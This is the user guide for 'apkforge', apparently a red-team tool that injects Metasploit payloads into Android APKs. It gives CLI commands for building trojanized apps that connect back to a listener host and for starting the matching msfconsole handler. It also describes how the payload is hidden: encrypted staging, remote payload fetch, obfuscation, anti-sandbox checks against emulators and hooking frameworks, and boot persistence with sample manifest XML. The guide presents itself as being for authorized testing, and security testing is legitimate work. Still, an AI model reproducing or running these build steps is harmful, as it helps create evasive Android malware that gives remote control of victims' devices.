# apkforge — Full User Guide

This is the complete walkthrough: install, verify your toolchain, build your first APK from the command line and from the GUI, understand what each option does, and check the result. Every screenshot below is from the actual application.

**For authorized penetration tests and red-team engagements only.** Every build or signing command needs `--authorized`; `--dry-run` only prints a plan. See [SECURITY.md](../SECURITY.md).

---

## Contents

1. [The idea in one minute](#1-the-idea-in-one-minute)
2. [Install and check](#2-install-and-check)
3. [Your first build (CLI)](#3-your-first-build-cli)
4. [The two pipelines](#4-the-two-pipelines)
5. [The GUI, tab by tab](#5-the-gui-tab-by-tab)
6. [Options explained](#6-options-explained)
7. [Persistence](#7-persistence)
8. [Verifying the result](#8-verifying-the-result)
9. [Working on a decoded APK](#9-working-on-a-decoded-apk)
10. [Troubleshooting quick reference](#10-troubleshooting-quick-reference)
11. [Brand assets and stickers](#11-brand-assets-and-stickers)

---

## 1. The idea in one minute

apkforge takes an APK you are authorized to test, injects a Metasploit payload, rebuilds and signs it, then runs checks on the finished file. There are two ways to carry the payload:

![Two pipelines](../assets/stickers/sticker-inline-vs-stealth.png)

- **inline** — copies the payload's smali classes into the app's dex. Simple, quick, no extra SDK.
- **stealth / encrypted** — seals the payload into an encrypted blob, obfuscates the loader, and optionally fetches the payload at runtime. No payload class or string appears in the APK.

Both are driven by the same code. The GUI is a front-end that builds CLI arguments and calls `cli.main(argv)` — there is no second implementation.

---

## 2. Install and check

Python 3.9+:

```bash
git clone <your-repo-url> apkforge
cd apkforge
pip install -r requirements.txt
```

Install the external tools (`java`, `apktool`, `aapt`, `zipalign`, `msfvenom`, `apksigner`; plus `javac`, `android.jar`, `d8.jar` for encrypted mode). Then confirm everything is present:

```bash
apkforge doctor
```

![Doctor tab showing toolchain status](images/02-forge-doctor.png)

`doctor` lists each tool with its path, version, and an install hint if missing. The same report is in the GUI under **Forge → Doctor**. If a tool is missing when the GUI starts, it shows a warning and jumps you straight to this tab.

Full platform instructions: [INSTALLATION.md](INSTALLATION.md).

---

## 3. Your first build (CLI)

Inline, the original workflow:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --lport 4444 \
  -o app-forged.apk --authorized
```

Stealth, with encryption, persistence and sandbox checks:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --lport 4444 \
  -o app-forged.apk --stealth --persist --authorized
```

Not sure what will happen? Preview the plan:

```bash
apkforge inject -a app.apk --lhost 10.0.0.5 --stealth --dry-run
```

When a build finishes you'll see a step-by-step summary and the artifact paths:

```
  [ok] decode target (1.89s)
  [ok] generate payload (0.01s)  payload.apk
  [ok] build loader (4.61s)  classes2.dex (14160 bytes)
  [ok] patch manifest (0.00s)  :rpqctayi
  [ok] inject hook (0.00s)  com.example.vault.MainActivity
  [ok] rebuild (0.44s)
  [ok] sign (0.38s)  apksigner (vault.jks)
  [ok] verify (0.20s)

result: SUCCESS
[+] trojanized APK: app-forged.apk
[+] stage blob: app-forged.stage.bin
stage key written to app-forged.stage.bin.key (mode 0600)
[+] run report: app-forged.report.json
```

Then start the matching handler:

```bash
apkforge handler --lhost 10.0.0.5 --lport 4444 --out handler.rc
msfconsole -r handler.rc
```

Every flag is in [CLI_REFERENCE.md](CLI_REFERENCE.md).

---

## 4. The two pipelines

### inline

The payload APK's `smali/com/metasploit/**` tree is copied into the target's dex, and the launchable activity is patched to start it. Permissions (at least `INTERNET`) are merged from the payload manifest. Needs only apktool + msfvenom. Payload strings are visible in the dex — fine for a quick, toolchain-light test.

### encrypted / stealth

Selected with `--stage-mode encrypted` or the `--stealth` preset. The sequence:

1. **Seal** the payload's `classes.dex` with AES-256-GCM into `assets/<random>/<random>.bin`. The key is random per build, split across two int arrays, and bound to the host package name.
2. **Compile and obfuscate** a Java loader through R8 (`-repackageclasses`), so class and method names change every build.
3. **Hide literals** — asset path, payload class, stage URLs and detection needles go into a sealed string table.
4. **Add layers** — anti-sandbox checks, optional boot persistence, optional staged delivery.
5. **Rebuild, align, sign, verify** — same as inline.

The loader decrypts in memory and writes the dex to `getCodeCacheDir()` only long enough for `DexClassLoader` to open it. On a real build, `strings` over every dex returns zero hits for `metasploit`, `frida`, `xposed`, `magisk`, `goldfish`, `qemu`, `test-keys`, the asset path and the C2 host.

**Limits, stated plainly:** a debugger on a running instance recovers the key (true of every packer); `DexClassLoader` is itself a detection signal; anti-sandbox is pattern matching. See [ARCHITECTURE.md](ARCHITECTURE.md) for the full mechanics and [the README limits section](../README.md#what-it-cant-do).

---

## 5. The GUI, tab by tab

Launch it:

```bash
python3 -m apkforge.designed_app
```

There is no `--gui` flag — it starts only as a module. Three top-level tabs: **Workshop**, **Forge**, **Process Log**.

### Forge → Build

![Forge Build tab](images/01-forge-build.png)

Everything needed for a build, on one page in four sections:

- **1 · Target APK** — pick the APK and output path with the file dialogs; optional activity override and dex-dir for multi-dex apps.
- **2 · Payload** — listener host/port, payload type, permission mode, and quick permission buttons (Internet, Camera, Location, Microphone, Contacts, SMS, Storage, Phone, Notifications, Overlay, Boot persist). These feed `--extra-permissions`.
- **3 · Stealth & Delivery** — choose *Inline* or *Stealth*. Required fields are labelled; advanced fields live under "Fine-tuning".
- **4 · Signing & Output** — automatic managed keystore or your own; advanced output options are collapsed by default.

Tick **"I am authorized to test this target"** at the bottom, then **Dry run** to preview or **BUILD APK** to run. After a successful build, **Open result in Workshop** decodes the output for editing.

### Forge → Doctor

![Doctor tab](images/02-forge-doctor.png)

Shows every external tool, its path, version, and install hint. This is the first place to look if a build fails on a missing dependency.

### Forge → Handler

![Handler tab](images/03-forge-handler.png)

Writes a matching `msfconsole` resource script from your LHOST/LPORT/payload and copies the launch command.

### Forge → Manifest

![Manifest tab](images/04-forge-manifest.png)

Edit permissions on a decoded folder without touching the editor. Filter the list, see a count, and get a warning for dangerous permissions. Changes are written to the manifest immediately.

### Forge → Smali

![Smali tab](images/05-forge-smali.png)

Search every `*.smali` file for text, with a result count and cap. Double-click a hit to open it in the Workshop editor; copy the selected line or beautify all.

### Forge → Inspector

![Inspector tab](images/06-forge-inspector.png)

Runs the post-build checks and shows them as a table with a pass/fail summary. Filter to failures only and export the results.

### Forge → Signing

![Signing tab](images/07-forge-signing.png)

Sign an existing APK with a managed or supplied keystore — the `apkforge sign` command in GUI form.

### Workshop

![Workshop tab](images/08-workshop.png)

Decode an APK with **Decompile APK**, or open an already-decoded folder. The file tree is on the left, a full-height editor on the right with line numbers and syntax highlighting for smali, JSON, XML and Java (note the `XML` badge). Buttons: **Save** (Ctrl+S), **Undo**, **Redo**, **Compare** (on-disk vs edited diff), **Beautify**. Broken smali is caught before it reaches apktool. **Rebuild & Sign APK** repacks the folder.

### Process Log

![Process Log tab](images/09-process-log.png)

Every line the CLI prints, in one monochrome stream. Useful for seeing exactly what a build did.

Settings (except passwords and keys) save to `~/.apkforge/gui-prefs.json` via **File → Save settings** (Ctrl+S).

---

## 6. Options explained

### Permissions

| Flag | Effect |
|---|---|
| `--permissions minimal` | add only `INTERNET` (default) |
| `--permissions all` | merge every permission from the payload APK |
| `--permissions camera,mic` | add a comma list (INTERNET always included) |
| `--extra-permissions PERM[,…]` | add custom permissions to the target manifest; full `android.permission.*` names or short names like `camera`, `mic` |

### Stealth

| Flag | Effect |
|---|---|
| `--stealth` | preset: encrypted + delay + persist + obfuscate |
| `--stage-mode {inline,encrypted}` | pipeline selection |
| `--anti-sandbox {off,delay,abort}` | what to do when a sandbox is detected; `delay` (default) stalls then continues, `abort` returns, `off` ignores |
| `--sandbox-checks LIST` | narrow to `emulator,debugger,hooks,root` |
| `--no-obfuscate` | skip R8 (debugging only; leaves readable names) |
| `--loader-package / --process-name` | override the randomized names |
| `--no-native-libs` | don't copy `lib/*.so` — meterpreter needs its native stage another way |
| `--strict-ioc` | fail the build if a payload string survives in any smali |

### Staged delivery

| Flag | Effect |
|---|---|
| `--stage-url URL` | fetch the sealed blob at runtime (repeatable) |
| `--stage-pin SHA256` | pin the server leaf certificate (repeatable) |
| `--stage-embed` | also embed the blob when using `--stage-url` |
| `--stage-out PATH` | where to write the hostable blob |

Without `--stage-embed`, the APK contains no payload at all. Open a blob for inspection:

```bash
apkforge stage open -i blob.bin --stage-key <hex> -o payload.dex
apkforge stage open -i blob.bin --stage-pass <passphrase> -o payload.dex
```

### Exit codes

`0` ok · `2` no authorization · `3` missing tool · `4` bad input · `5` payload failed · `6` decode/rebuild failed · `7` sign/verify failed · `1` unexpected (`APKFORGE_DEBUG=1` for a traceback).

---

## 7. Persistence

`--persist` makes the payload survive a reboot. It adds three things:

1. `android.permission.RECEIVE_BOOT_COMPLETED` to the manifest.
2. A `BroadcastReceiver` with a `BOOT_COMPLETED` / `QUICKBOOT_POWERON` / `MY_PACKAGE_REPLACED` intent-filter.
3. The receiver and service in the same random `android:process`, so a host-app crash doesn't kill the payload.

`LOCKED_BOOT_COMPLETED` is deliberately omitted — the loader uses credential-encrypted storage, which doesn't exist before the first unlock.

What a built manifest looks like:

```xml
<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
...
<service android:name="org.palo.dnqrw.g" android:process=":rpqctayi" android:exported="false"/>
<receiver android:name="org.palo.dnqrw.e" android:process=":rpqctayi" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.BOOT_COMPLETED"/>
    <action android:name="android.intent.action.QUICKBOOT_POWERON"/>
    <action android:name="android.intent.action.MY_PACKAGE_REPLACED"/>
  </intent-filter>
</receiver>
```

The verifier's **"Boot receiver declared"** check confirms all three triggers survive into the shipped APK. This is covered end-to-end by `tests/test_persistence.py`, including a real build that decodes the output and inspects the manifest.

On Android 8+, a boot receiver can't launch a background service directly; the loader uses a foreground-compatible start path. Some OEM ROMs block boot receivers — whitelist the app to auto-start if needed.

---

## 8. Verifying the result

Every build runs these automatically and aborts on failure: signature verifies, `zipalign -c -p 4` passes, package name and launchable activity unchanged, hook present, hook target in the shipped dex, sealed asset present and not plaintext, loader dex + entry method signature confirmed by `dexdump`, service `exported=false`, boot receiver with all triggers.

Re-run checks on any artifact:

```bash
apkforge verify -a app-forged.apk --package com.example.app --ioc metasploit
```

The **Inspector** tab (see above) renders the same checks as a table. `apksigner` also writes an `<output>.apk.idsig` sidecar, used only for `adb install --incremental`; the APK is complete without it.

---

## 9. Working on a decoded APK

The Workshop edits plain files from an apktool decode:

- **File tree** with per-file sizes.
- **Text editor** with line numbers, undo/redo, Ctrl+S, and syntax highlighting.
- **Compare** shows a unified diff of the on-disk file versus your edit.
- **Beautify** reformats XML (pretty print), smali (normalised indentation) and JSON; malformed input is rejected, not mangled.
- **Permission editor** (Forge → Manifest) lists every `<uses-permission>`, adds from a curated list or any custom `android.permission.*` name, and removes selected ones.
- **Rebuild & Sign** repacks the folder, aligns and signs via `apkforge rebuild`.

From the CLI:

```bash
apkforge rebuild -s decoded/ -o rebuilt.apk --authorized
```

---

## 10. Troubleshooting quick reference

| Symptom | Likely cause / fix |
|---|---|
| `exit 2` | missing `--authorized` |
| `exit 3` | a tool is missing — run `apkforge doctor` |
| `ModuleNotFoundError: PyQt6` | `pip install PyQt6` or `sudo apt install python3-pyqt6` |
| GUI shows "Backend not available" | Doctor tab lists the missing tools |
| GUI tests fail headless | set `QT_QPA_PLATFORM=offscreen` |
| `TypeError ... 'fromline'` on Compare | fixed in v0.4.2 — update to the current build |
| payload strings still in the dex | you're in inline mode; use `--stealth` and `--strict-ioc` |
| boot receiver not firing | check the decoded manifest; some OEM ROMs block boot receivers |
| `android.jar` / `d8.jar` not found | set `APKFORGE_ANDROID_JAR` / `APKFORGE_D8_JAR` |
| unexpected error, `exit 1` | re-run with `APKFORGE_DEBUG=1` for a traceback |

Full list: [TROUBLESHOOTING.md](TROUBLESHOOTING.md).

---

## 11. Brand assets and stickers

All brand assets are under `assets/`. SVGs are the source of truth; PNGs are pre-rendered.

| Asset | Use |
|---|---|
| `assets/logo.svg` / `logo.png` | square emblem — hexagonal forge seal with an angular monogram and a molten seam |
| `assets/logo-banner.svg` / `logo-banner.png` | header banner with wordmark |
| `assets/favicon.png` | 64px favicon |
| `.github/social-preview.png` | GitHub social preview |

Stickers (SVG + PNG) in `assets/stickers/`:

![apkforge sticker](../assets/stickers/sticker-apkforge.png)

![authorized use only sticker](../assets/stickers/sticker-authorized.png)

- `sticker-apkforge` — die-cut logo sticker.
- `sticker-authorized` — "Authorized use only" reminder.
- `sticker-inline-vs-stealth` — the two-pipeline explainer shown at the top of this guide.

Feel free to reuse them in authorized-engagement decks and reports.

---

<p align="center"><img src="../assets/logo.svg" width="80" alt="apkforge"></p>
